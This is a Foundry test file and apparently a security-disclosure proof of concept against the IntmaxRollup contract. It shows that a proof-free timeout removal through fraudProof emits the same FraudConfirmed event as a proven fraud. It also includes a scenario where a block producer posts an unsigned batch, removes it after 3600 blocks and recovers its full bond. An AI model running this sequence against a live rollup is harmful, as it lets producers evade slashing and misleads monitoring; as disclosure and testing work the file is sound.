// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {Vm} from "forge-std/Vm.sol";
import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {IPinnedMleVerifierV2} from "../src/IPinnedMleVerifierV2.sol";
import {BlobKZGVerifierExt} from "../src/BlobKZGVerifier.sol";
import {CloseFundingMaterializer} from "../src/CloseFundingMaterializer.sol";
import {TestProofDaVerifier} from "./helpers/ProofDaTestHelper.sol";
import {MockPinnedMleVerifierV2} from "./helpers/MockPinnedMleVerifierV2.sol";

/// @dev Minimal settlement-manager surface read by `CloseFundingMaterializer.bindManager`.
///      Not the target of the attack.
contract FraudTimeoutPocManager {
    bytes4 public immutable channelId;
    address public immutable registry;
    address public immutable closeFundingMaterializer;
    uint8 public channelStatus = 0; // Active
    uint64 public closeRequestGeneration;

    constructor(bytes4 channelId_, address registry_, address materializer_) {
        channelId = channelId_;
        registry = registry_;
        closeFundingMaterializer = materializer_;
    }
}

/// @dev Non-target validity verifier stub returning the proof-dependent rejection verdict (0 = INVALID)
///      to compare the emitted `FraudConfirmed` log shape of a proven fraud against a timeout removal.
contract FraudTimeoutRejectingVerifier is IPinnedMleVerifierV2 {
    uint256 public constant override allowedChainId = 31337;

    function core() external view override returns (address) {
        return address(this);
    }

    function verifyCompactPublicInputs(bytes calldata) external pure override returns (uint256[] memory) {
        revert("unused");
    }

    function fraudVerdictCompact(bytes calldata, bytes32) external pure override returns (uint8) {
        return 0;
    }
}

/// @notice PoC attacking the unmodified `IntmaxRollup` (and `CloseFundingMaterializer`):
///         proof-free timeout removal via `fraudProof` after `FINALIZE_DEADLINE_BLOCKS` (3600)
///         forfeits nothing yet emits the exact same unscoped `FraudConfirmed(id, prover)` event
///         (no fraud flag, no channel discriminator) as a proven fraud. Paired with `main.js`,
///         which feeds this event shape into the unmodified `node/` watcher and classifiers.
contract FraudConfirmedTimeoutConflatedTest is Test {
    bytes32 internal constant FRAUD_CONFIRMED_TOPIC = keccak256("FraudConfirmed(uint256,address)");
    uint256 internal constant BASE_STAKE = 0.1 ether;
    uint256 internal constant POST_STAKE = 0.001 ether;
    uint256 internal constant FINALIZE_DEADLINE_BLOCKS = 3600;

    address internal producer = makeAddr("producer");
    address internal reporter = makeAddr("reporter");
    address internal treasury = makeAddr("treasury");

    function setUp() public {
        vm.deal(producer, 20 ether);
        vm.deal(reporter, 20 ether);
    }

    /// @dev Deploy an unmodified `IntmaxRollup`, register channels 7 and 9 via `registerChannel`,
    ///      and bind mock managers on a real `CloseFundingMaterializer`.
    function _deployRollupWithMaterializer(IPinnedMleVerifierV2 validityVerifier)
        internal
        returns (IntmaxRollup r, CloseFundingMaterializer materializer)
    {
        MockPinnedMleVerifierV2 mock = new MockPinnedMleVerifierV2(31337);
        r = new IntmaxRollup(treasury, validityVerifier, mock, bytes32(0), BASE_STAKE, POST_STAKE);
        r.setKzgVerifier(BlobKZGVerifierExt(address(new TestProofDaVerifier())));
        r.setBlockProducer(producer, true);

        _registerSyntheticChannel(r, 7, 100);
        _registerSyntheticChannel(r, 9, 200);

        materializer = new CloseFundingMaterializer(r, mock, mock, mock);
        FraudTimeoutPocManager m7 = new FraudTimeoutPocManager(bytes4(uint32(7)), address(r), address(materializer));
        FraudTimeoutPocManager m9 = new FraudTimeoutPocManager(bytes4(uint32(9)), address(r), address(materializer));
        r.registerSettlementManager(address(m7));
        r.registerSettlementManager(address(m9));
        assertEq(materializer.managerOfChannel(7), address(m7), "channel 7 bound");
        assertEq(materializer.managerOfChannel(9), address(m9), "channel 9 bound");
    }

    function _registerSyntheticChannel(IntmaxRollup r, uint32 channelId, uint256 seed) internal {
        bytes32[] memory memberPkGs = new bytes32[](2);
        bytes32[] memory pkBs = new bytes32[](2);
        bytes32[] memory regevPkDigests = new bytes32[](2);
        address[] memory recipients = new address[](2);
        for (uint256 i = 0; i < 2; i++) {
            uint256 s = seed + i + 1;
            memberPkGs[i] = bytes32(s);
            pkBs[i] = bytes32(s + 10);
            regevPkDigests[i] = bytes32(s + 20);
            recipients[i] = address(uint160(s + 30));
        }
        r.registerChannel(channelId, 0, 0, memberPkGs, pkBs, regevPkDigests, recipients);
    }

    function _postBatch(IntmaxRollup r, address prod, bytes32 pin, IntmaxRollup.SubBlock[] memory batch) internal {
        vm.prank(prod);
        r.postBlockAndSubmit(batch, bytes32(0), 0, bytes32(0), pin);
    }

    function _sb(uint32 ch, uint32 keyId, uint64 ts) private pure returns (IntmaxRollup.SubBlock memory) {
        uint32[] memory ids = new uint32[](1);
        ids[0] = keyId;
        return IntmaxRollup.SubBlock({channelId: ch, timestamp: ts, txTreeRoot: bytes32(uint256(ts)), keyIds: ids});
    }

    function _batchSigned7() private pure returns (IntmaxRollup.SubBlock[] memory b) {
        b = new IntmaxRollup.SubBlock[](1);
        b[0] = _sb(7, 1, 1);
    }

    function _batchMixed() private pure returns (IntmaxRollup.SubBlock[] memory b) {
        b = new IntmaxRollup.SubBlock[](3);
        b[0] = _sb(7, 1, 2);
        b[1] = _sb(9, 0, 3); // unsigned: must not advance channel 9's journal
        b[2] = _sb(7, 1, 4);
    }

    function _batchSigned9() private pure returns (IntmaxRollup.SubBlock[] memory b) {
        b = new IntmaxRollup.SubBlock[](1);
        b[0] = _sb(9, 1, 5);
    }

    function _extractFraudLogs(Vm.Log[] memory logs) internal pure returns (Vm.Log[] memory matched) {
        uint256 count;
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].topics.length > 0 && logs[i].topics[0] == FRAUD_CONFIRMED_TOPIC) count++;
        }
        matched = new Vm.Log[](count);
        uint256 idx;
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].topics.length > 0 && logs[i].topics[0] == FRAUD_CONFIRMED_TOPIC) {
                matched[idx++] = logs[i];
            }
        }
    }

    function _piHash(IntmaxRollup.ValidityPublicInputs memory pis) private pure returns (bytes32) {
        return keccak256(
            abi.encodePacked(
                pis.initialBlockNumber,
                pis.initialBlockChain,
                pis.initialExtCommitment,
                pis.finalBlockNumber,
                pis.finalBlockChain,
                pis.finalExtCommitment,
                pis.prover
            )
        );
    }

    function _piLimbs(bytes32 h) private pure returns (uint256[] memory limbs) {
        limbs = new uint256[](8);
        for (uint256 i = 0; i < 8; ++i) {
            limbs[i] = (uint256(h) >> (224 - i * 32)) & 0xFFFFFFFF;
        }
    }

    /// @notice At `+3600` blocks the submission survives; at `+3601` empty-proof `fraudProof`
    ///         rolls back target and later submissions, restores materializer journals, forfeits
    ///         nothing, and still emits unscoped `FraudConfirmed(1, reporter)`.
    function test_timeoutDeadlineRollbackJournalAndFraudConfirmedEvent() public {
        (IntmaxRollup r, CloseFundingMaterializer materializer) =
            _deployRollupWithMaterializer(new MockPinnedMleVerifierV2(31337));

        vm.prank(producer);
        r.depositBond{value: 1 ether}();
        bytes32 pin = r.pendingChainsPin();

        // id 0: block 1 signed by channel 7
        _postBatch(r, producer, pin, _batchSigned7());
        // id 1: block 2 signed 7, block 3 unsigned 9, block 4 signed 7
        _postBatch(r, producer, pin, _batchMixed());
        // id 2: block 5 signed by channel 9
        _postBatch(r, producer, pin, _batchSigned9());

        assertEq(r.blockNumber(), 5, "five blocks posted");
        assertEq(materializer.lastPostedBlock(7), 4, "channel 7 journal");
        assertEq(materializer.lastPostedBlock(9), 5, "channel 9 journal");
        uint64 submittedAt = r.getSubmission(1).submittedAtBlock;

        // Exactly +3600 blocks: not timed out yet.
        vm.roll(uint256(submittedAt) + FINALIZE_DEADLINE_BLOCKS);
        IntmaxRollup.ValidityPublicInputs memory emptyPis;
        vm.prank(reporter);
        assertFalse(r.fraudProof(1, bytes32(0), emptyPis, ""), "still live at +3600");
        assertEq(r.nextSubmissionId(), 3, "nothing truncated at boundary");
        assertEq(r.blockNumber(), 5, "no rollback at boundary");

        // At +3601 blocks: proof-free timeout truncates ids 1 and 2, forfeits nothing, emits FraudConfirmed.
        vm.roll(uint256(submittedAt) + FINALIZE_DEADLINE_BLOCKS + 1);
        vm.recordLogs();
        vm.prank(reporter);
        bool removed = r.fraudProof(1, bytes32(0), emptyPis, "");
        Vm.Log[] memory fraudLogs = _extractFraudLogs(vm.getRecordedLogs());

        assertTrue(removed, "timeout removal succeeds");
        assertEq(r.nextSubmissionId(), 1, "ids 1 and 2 truncated");
        assertEq(r.blockNumber(), 1, "chain rolled back before target");
        assertTrue(r.blockHashChainAt(1) != bytes32(0), "block 1 kept");
        assertEq(r.blockHashChainAt(2), bytes32(0), "block 2 cleared");
        assertEq(r.blockHashChainAt(3), bytes32(0), "block 3 cleared");
        assertEq(r.blockHashChainAt(4), bytes32(0), "block 4 cleared");
        assertEq(r.blockHashChainAt(5), bytes32(0), "block 5 cleared");
        assertEq(materializer.lastPostedBlock(7), 1, "channel 7 journal restored to 1");
        assertEq(materializer.lastPostedBlock(9), 0, "channel 9 journal restored to 0");
        (, uint48 posted,) = r.bonds(producer);
        assertEq(posted, 1, "only surviving post counted");
        assertEq(r.pendingWithdrawals(reporter), 0, "timeout removal pays nothing");
        assertEq(r.pendingWithdrawals(treasury), 0, "timeout removal forfeits nothing");
        assertTrue(r.getSubmission(0).commitment != bytes32(0), "id 0 survives");
        assertEq(r.getSubmission(1).commitment, bytes32(0), "id 1 deleted");
        assertEq(r.getSubmission(2).commitment, bytes32(0), "id 2 deleted");

        assertEq(fraudLogs.length, 1, "timeout removal emits FraudConfirmed");
        assertEq(fraudLogs[0].topics.length, 3, "only id and prover topics");
        assertEq(uint256(fraudLogs[0].topics[1]), 1, "submission id");
        assertEq(address(uint160(uint256(fraudLogs[0].topics[2]))), reporter, "caller named as prover");
        assertEq(fraudLogs[0].data.length, 0, "no channel id or fraud flag in data");
        emit log_named_uint("FraudConfirmed emitted on proof-free timeout removal", fraudLogs.length);
    }

    /// @notice A proven fraud (bond forfeited 90/10) and a proof-free timeout removal (zero
    ///         forfeiture) emit byte-identical `FraudConfirmed(id, caller)` event layouts.
    function test_provenFraudAndTimeoutEmitIndistinguishableEventShape() public {
        // Instance A: proven fraud via rejecting verifier.
        (IntmaxRollup rFraud,) = _deployRollupWithMaterializer(new FraudTimeoutRejectingVerifier());
        vm.prank(producer);
        rFraud.depositBond{value: 1 ether}();
        bytes32 pinFraud = rFraud.pendingChainsPin();
        _postBatch(rFraud, producer, pinFraud, _batchSigned7());

        IntmaxRollup.ValidityPublicInputs memory emptyPis;
        vm.recordLogs();
        vm.prank(reporter);
        assertTrue(rFraud.fraudProof(0, bytes32(0), emptyPis, ""), "proven fraud convicts");
        Vm.Log[] memory provenLogs = _extractFraudLogs(vm.getRecordedLogs());

        uint256 expectedForfeited = BASE_STAKE + POST_STAKE;
        uint256 expectedReward = (expectedForfeited * 90) / 100;
        assertEq(rFraud.pendingWithdrawals(reporter), expectedReward, "proven fraud pays 90%");
        assertEq(rFraud.pendingWithdrawals(treasury), expectedForfeited - expectedReward, "proven fraud pays 10%");

        // Instance B: proof-free timeout removal via non-rejecting verifier.
        (IntmaxRollup rTimeout,) = _deployRollupWithMaterializer(new MockPinnedMleVerifierV2(31337));
        vm.prank(producer);
        rTimeout.depositBond{value: 1 ether}();
        bytes32 pinTimeout = rTimeout.pendingChainsPin();
        _postBatch(rTimeout, producer, pinTimeout, _batchSigned7());
        uint64 submittedAt = rTimeout.getSubmission(0).submittedAtBlock;

        vm.roll(uint256(submittedAt) + FINALIZE_DEADLINE_BLOCKS + 1);
        vm.recordLogs();
        vm.prank(reporter);
        assertTrue(rTimeout.fraudProof(0, bytes32(0), emptyPis, ""), "timeout removes");
        Vm.Log[] memory timeoutLogs = _extractFraudLogs(vm.getRecordedLogs());

        assertEq(rTimeout.pendingWithdrawals(reporter), 0, "timeout pays 0");
        assertEq(rTimeout.pendingWithdrawals(treasury), 0, "timeout forfeits 0");

        // Event shape is identical: same topic0, same topic count, same indexed args, empty data.
        assertEq(provenLogs.length, 1);
        assertEq(timeoutLogs.length, 1);
        assertEq(provenLogs[0].topics.length, timeoutLogs[0].topics.length);
        assertEq(provenLogs[0].topics[0], timeoutLogs[0].topics[0]);
        assertEq(provenLogs[0].topics[1], timeoutLogs[0].topics[1]);
        assertEq(provenLogs[0].topics[2], timeoutLogs[0].topics[2]);
        assertEq(provenLogs[0].data.length, 0);
        assertEq(timeoutLogs[0].data.length, 0);
    }

    /// @notice Attack scenario A: an allow-listed block producer posts an unsigned sub-block batch
    ///         (`keyIds = [0]`, bypassing `recordPost`) with unattested proof bytes so `_verifyFraud`
    ///         cannot convict during the 3600-block window, then triggers empty-proof timeout removal
    ///         at `+3601`, emits `FraudConfirmed`, and withdraws 100% of its bond.
    function test_unsignedBatchTimesOutForfeitsNothingAndProducerRecoversFullBond() public {
        (IntmaxRollup r,) = _deployRollupWithMaterializer(new MockPinnedMleVerifierV2(31337));
        uint256 bondAmount = BASE_STAKE + POST_STAKE;
        bytes memory unattestedProof = hex"deadbeef";

        IntmaxRollup.SubBlock[] memory batch = new IntmaxRollup.SubBlock[](1);
        batch[0] = _sb(7, 0, 1); // unsigned sub-block

        bytes32 pin = r.pendingChainsPin();
        uint256 prodBalBefore = producer.balance;
        vm.prank(producer);
        r.postBlockAndSubmit{value: bondAmount}(
            batch, keccak256(unattestedProof), uint32(unattestedProof.length), bytes32(0), pin
        );

        // During the 3600-block window, unattested proof bytes cannot be convicted.
        IntmaxRollup.ValidityPublicInputs memory emptyPis;
        vm.prank(reporter);
        assertFalse(r.fraudProof(0, bytes32(0), emptyPis, unattestedProof), "unattested proof cannot convict");

        // After +3601 blocks, anyone (here the producer itself) triggers empty-proof timeout removal.
        uint64 submittedAt = r.getSubmission(0).submittedAtBlock;
        vm.roll(uint256(submittedAt) + FINALIZE_DEADLINE_BLOCKS + 1);
        vm.recordLogs();
        vm.prank(producer);
        assertTrue(r.fraudProof(0, bytes32(0), emptyPis, ""), "timeout removal succeeds");
        Vm.Log[] memory fraudLogs = _extractFraudLogs(vm.getRecordedLogs());
        assertEq(fraudLogs.length, 1, "emits FraudConfirmed");
        assertEq(uint256(fraudLogs[0].topics[1]), 0, "submission id 0");
        assertEq(address(uint160(uint256(fraudLogs[0].topics[2]))), producer, "producer named as prover");

        // Full bond is unlocked and withdrawable (zero forfeiture).
        (uint96 bondLeft, uint48 posted, uint48 released) = r.bonds(producer);
        assertEq(bondLeft, bondAmount, "bond completely intact");
        assertEq(posted, 0, "posted decremented");
        assertEq(released, 0, "released unchanged");

        vm.prank(producer);
        r.withdrawBond(bondAmount);
        assertEq(producer.balance, prodBalBefore, "producer recovers 100% of bond");
    }

    /// @notice Finalized-height guard: empty-proof timeout removal cannot reach at or below
    ///         `latestFinalizedBlockNumber`, and a later timed-out submission stops at F.
    function test_finalizedGuardBlocksAtOrBelowFinalized() public {
        (IntmaxRollup r,) = _deployRollupWithMaterializer(new MockPinnedMleVerifierV2(31337));
        vm.prank(producer);
        r.depositBond{value: 1 ether}();
        bytes32 pin = r.pendingChainsPin();

        IntmaxRollup.SubBlock[] memory b1 = new IntmaxRollup.SubBlock[](1);
        b1[0] = _sb(7, 0, 1);
        vm.prank(producer);
        r.postBlockAndSubmit(b1, bytes32(0), 0, bytes32(0), pin);

        bytes32 stateRoot = keccak256("finalized_root");
        IntmaxRollup.SubBlock[] memory b2 = new IntmaxRollup.SubBlock[](1);
        b2[0] = _sb(7, 0, 2);
        vm.prank(producer);
        r.postBlockAndSubmit(b2, bytes32(0), 0, stateRoot, pin);

        IntmaxRollup.ValidityPublicInputs memory vpis = IntmaxRollup.ValidityPublicInputs({
            initialBlockNumber: 0,
            initialBlockChain: r.blockHashChainAt(0),
            initialExtCommitment: r.latestFinalizedStateRoot(),
            finalBlockNumber: 2,
            finalBlockChain: r.blockHashChainAt(2),
            finalExtCommitment: stateRoot,
            prover: address(0)
        });
        bytes memory proof = abi.encode(_piLimbs(_piHash(vpis)));
        assertTrue(r.finalize(1, stateRoot, vpis, proof), "finalize succeeds");
        assertEq(r.latestFinalizedBlockNumber(), 2, "F = 2");

        IntmaxRollup.ValidityPublicInputs memory emptyPis;
        vm.roll(block.number + FINALIZE_DEADLINE_BLOCKS + 1);
        vm.expectRevert(IntmaxRollup.SubmissionBeforeFinalizedBlock.selector);
        r.fraudProof(0, bytes32(0), emptyPis, "");
        vm.expectRevert(IntmaxRollup.SubmissionAlreadyFinalized.selector);
        r.fraudProof(1, bytes32(0), emptyPis, "");

        IntmaxRollup.SubBlock[] memory b3 = new IntmaxRollup.SubBlock[](1);
        b3[0] = _sb(7, 0, 3);
        vm.prank(producer);
        r.postBlockAndSubmit(b3, bytes32(0), 0, bytes32(0), pin);
        uint64 sub2At = r.getSubmission(2).submittedAtBlock;
        vm.roll(uint256(sub2At) + FINALIZE_DEADLINE_BLOCKS + 1);
        bytes32 chainAt2 = r.blockHashChainAt(2);
        vm.prank(reporter);
        assertTrue(r.fraudProof(2, bytes32(0), emptyPis, ""), "later submission removable");
        assertEq(r.blockNumber(), 2, "rollback stops at F");
        assertEq(r.blockHashChainAt(2), chainAt2, "finalized hash chain intact");
        assertEq(r.blockHashChainAt(3), bytes32(0), "block 3 cleared");
        assertTrue(r.isFinalizedStateRoot(stateRoot), "finalized root intact");
    }
}
